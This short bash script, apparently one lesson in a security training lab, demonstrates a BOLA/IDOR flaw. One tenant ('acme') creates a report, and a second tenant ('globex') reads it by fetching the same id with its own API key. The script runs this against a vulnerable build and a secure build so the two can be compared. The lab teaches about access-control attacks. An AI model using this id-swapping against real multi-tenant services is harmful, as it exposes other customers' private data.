#!/bin/bash
# 08｜BOLA／IDOR：acme 存了一份報告，globex 改網址上的 id 就讀得到
. "$(dirname "$0")/lib.sh"
A='X-API-Key: key-acme-123'; G='X-API-Key: key-globex-456'
for U in $KV $KS; do
  echo "######## $([ $U = $KV ] && echo 漏洞版 || echo 安全版)"
  run "curl -s -X POST '$U/reports?vendor=ivanti' -H '$A'"
  run "curl -s $U/reports/1 -H '$A'"
  run "curl -s -w ' [%{http_code}]' $U/reports/1 -H '$G'"
done
